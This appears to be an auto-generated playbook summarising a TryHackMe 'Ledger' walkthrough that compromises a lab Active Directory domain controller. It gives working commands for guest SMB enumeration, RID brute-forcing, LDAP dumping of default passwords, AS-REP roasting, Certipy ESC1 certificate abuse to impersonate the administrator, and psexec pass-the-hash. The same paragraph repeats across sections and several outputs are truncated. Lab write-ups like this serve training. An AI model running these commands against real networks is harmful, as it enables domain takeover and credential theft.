# Ledger — TryHackMe Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-147FAA145D069CFA`
> Repository: local/ingest-medium-86c9367492
> Original path: /tmp/opencode/ingest_medium/wayback_ledger.html
> Source: 
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Initial nmap scanning revealed a Windows domain controller with the usual suspects: DNS (53), Kerberos (88), RPC (135), SMB (445), LDAP (389/636), and RDP (3389). The domain identified as thm.local with hostnamelabyrinth.thm.local. Nothing crazy here, but it is good to note that we have 2 http ports open (80/443) and RDP. Surprisingly no WinRM so we will have to get a shell through SMB or just RDP in. We shall see!

## Concept

Initial nmap scanning revealed a Windows domain controller with the usual suspects: DNS (53), Kerberos (88), RPC (135), SMB (445), LDAP (389/636), and RDP (3389). The domain identified as thm.local with hostnamelabyrinth.thm.local. Nothing crazy here, but it is good to note that we have 2 http ports open (80/443) and RDP. Surprisingly no WinRM so we will have to get a shell through SMB or just RDP in. We shall see!

## Objective

Reproduce the documented solution for Ledger — TryHackMe Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration / Info Gathering
- SMB
- HTTP
- General AD Attacks

## Tools

nmap, gobuster, ffuf, dirb, python, crackmapexec, impacket, bloodhound

## Phases

### enumeration: Enumeration / Info Gathering

Initial nmap scanning revealed a Windows domain controller with the usual suspects: DNS (53), Kerberos (88), RPC (135), SMB (445), LDAP (389/636), and RDP (3389). The domain identified as thm.local with hostnamelabyrinth.thm.local. Nothing crazy here, but it is good to note that we have 2 http ports open (80/443) and RDP. Surprisingly no WinRM so we will have to get a shell through SMB or just RDP in. We shall see!

**Expected:** Starting Nmap 7.95 (  ) at 2025-08-29 20:54 EDT
Nmap scan report for {target_ip}
Host is up (0.14s latency).
Not shown: 986 closed tcp ports (reset)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Microsoft IIS httpd 10.0
|_http-title: IIS Windows Server
| http-methods: 
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2025-08-30 00:55:07Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: thm.local0., Site: Default-First-Site-Name)
|_ssl-date: 2025-08-30T00:56:11+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=labyrinth.thm.local
| Subject Alternative Name: othername: {target_ip}.{target_ip}.1:, DNS:labyrinth.thm.local
| Not valid before: 2025-08-30T0

### analysis: SMB

First thing I’m going to look at is null authentication and guest auth before looking at the web servers We do get authentication as a guest, but the shares don’t really give anything important. We can come back to this as a last resort to enumerate, but out of all the default shares this one probably isn’t going to be anything good.

**Expected:** ┌──(kali㉿kali)-[~/THM/Ledger]
└─$ nxc smb {target_ip} -u 'Guest' -p '' --shares
SMB         {target_ip}    445    LABYRINTH        [*] Windows 10 / Server 2019 Build 17763 x64 (name:LABYRINTH) (domain:thm.local) (signing:True) (SMBv1:False)
SMB         {target_ip}    445    LABYRINTH        [+] thm.local\\Guest: 
SMB         {target_ip}    445    LABYRINTH        [*] Enumerated shares
SMB         {target_ip}    445    LABYRINTH        Share           Permissions     Remark
SMB         {target_ip}    445    LABYRINTH        -----           -----------     ------
SMB         {target_ip}    445    LABYRINTH        ADMIN$                          Remote Admin
SMB         {target_ip}    445    LABYRINTH        C$                              Default share
SMB         {target_ip}    445    LABYRINTH        IPC$            READ            Remote IPC
SMB         {target_ip}    445    LABYRINTH        NETLOGON                        Logon server share 
SMB         {target_ip}    445

### analysis: HTTP

We find only one directory, that being aspnet_client Though on both 80 and 443 they are the same 403 result Doing some more enumeration (both subdir and dir) we find the following: Unfortunately, it’s looking like the same story here (unsurprisingly) I also found this article, which is a list of aspnet_client information and fuzzing. Regardless, we get a hit! This is a version for asp net and it appears to be very vulnerable! Another thing I forgot to check is the SSL Certificate on the web serv

**Expected:** ┌──(kali㉿kali)-[~/THM/Ledger]
└─$ gobuster dir -u  -w /usr/share/wordlists/dirb/big.txt -t 40
===============================================================
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     
[+] Method:                  GET
[+] Threads:                 40
[+] Wordlist:                /usr/share/wordlists/dirb/big.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.6
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/aspnet_client        (Status: 301) [Size: 157] [--> ]
Progress: 20469 / 20470 (100.00%)
===============================================================
Finished
==================
...
└─$ ffuf -w /usr/share/wordlists/dirb/big.txt -recursion -u 
...
/'___\\  /'___\\           /'___\\       
       /\\ \\__/ /\\ \\__/  __  __  /\\ \\__/

### exploitation: General AD Attacks

Since we have Guest authentication, that is kind of all we need to start launching some attacks. For example, we can find a HUGE list of users by rid-bruting We can create user list with the following command: The list of users doesn’t help us a *ton* at this point. We could do some password guessing attempts (Season + Year + Special Char) but I’m going to hold off at this point. I’m going to see if I can fire off other attacks. Hmm, asreproasting and kerberoasting don’t work

**Expected:** grep "SidTypeUser" users.txt | cut -d '\' -f2 | cut -d ' ' -f1 > newusers.txt

### analysis: LDAPSearch

We get a bunch of information back including Descriptions of user objects

```bash
cat ldapsearch.txt | grep description
```

**Expected:** ldapsearch -x -H ldap://{target_ip} -b "dc=thm,dc=local" > ldapsearch.txt

### analysis: ASReproasting

We get a bunch of hashes but none of them crack unfortunately

**Expected:** ┌──(kali㉿kali)-[~/THM/Ledger]
└─$ nxc ldap labyrinth.thm.local -u IVY_WILLIS -p 'CHANGEME2023!' --asreproast hash.txt
LDAP        {target_ip}    389    LABYRINTH        [*] Windows 10 / Server 2019 Build 17763 (name:LABYRINTH) (domain:thm.local) (signing:None) (channel binding:Never) 
LDAP        {target_ip}    389    LABYRINTH        [+] thm.local\\IVY_WILLIS:CHANGEME2023! 
LDAP        {target_ip}    389    LABYRINTH        [*] Total of records returned 5
LDAP        {target_ip}    389    LABYRINTH        $krb5asrep$23$SHELLEY_BEARD@THM.LOCAL:dbe55c96ae6f419841953d85e0ac9718$05fbc0afd216434cad7fb1aae550553e2e9ce76112d9c9302eb3071b7b6ec45a9c96af2dba9e421418c0d6aa503432e62fa587ede2c7cd27b14b2229bd9d2124a94d9b5c016c7e3c7711338ac8ed2732bd4b32ada6bd7471655d4e6f1dae0c163bd6a6cd4b056e0267bf0d51bfd1ff48c9b5c8cb71c461a050bc599de3a6485cca4605efa3dedc0e9e159a49e7d686a733c5aaaadca822a25ab5584d2cc727929a79fae1c59af5ecd53fb28fab64c1b6e77d7230d411691eb0c05876a466dc22faadef2d18dc163d57ad970f22a99

### privilege_escalation: PrivEsc

For PrivEsc, we can actually callback to the HTTPS CA Authority! How could I forget! We can use Certipy to locate any vulnerable CA templates that may be present on the DC. It’s vulnerable to ESC1! — https://viperone.gitbook.io/pentest-everything/everything/everything-active-directory/adcs/esc1 We get a hash for the Carey_fields DA. However, this one doesn’t work for some reason. Instead, we have to get the hash for bradley, which is the user we saw before to FINALLY pwn this machine. I had a ha

```bash
impacket-psexec thm.local/bradley_ortiz@labyrinth.thm.local -hashes aad3b435b51404eeaad3b435b51404ee:16ec31963c93240962b7e60fd97b495d
```

**Expected:** certipy-ad find -u SUSANNA_MCKNIGHT -p 'CHANGEME2023!' -dc-ip {target_ip} -target thm.local -vulnerable -enabled
...
certipy-ad req -u 'SUSANNA_MCKNIGHT@thm.local' -p 'CHANGEME2023!' \\
  -ca 'thm-LABYRINTH-CA' \\
  -template 'ServerAuth' \\
  -upn 'administrator@thm.local' \\
  -dc-ip {target_ip} \\
  -target labyrinth.thm.local
  
  #CERTIPY CAN BE REALLY FINICKY. PROVIDE BOTH TARGET FQDN AND DC-IP

## Source

- Repository: `local/ingest-medium-86c9367492`
- Path: `/tmp/opencode/ingest_medium/wayback_ledger.html`
- Commit: ``
- URL: 
- Source: https://medium.com/@NTHSec/ledger-tryhackme-walkthrough-21d6013ec761

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
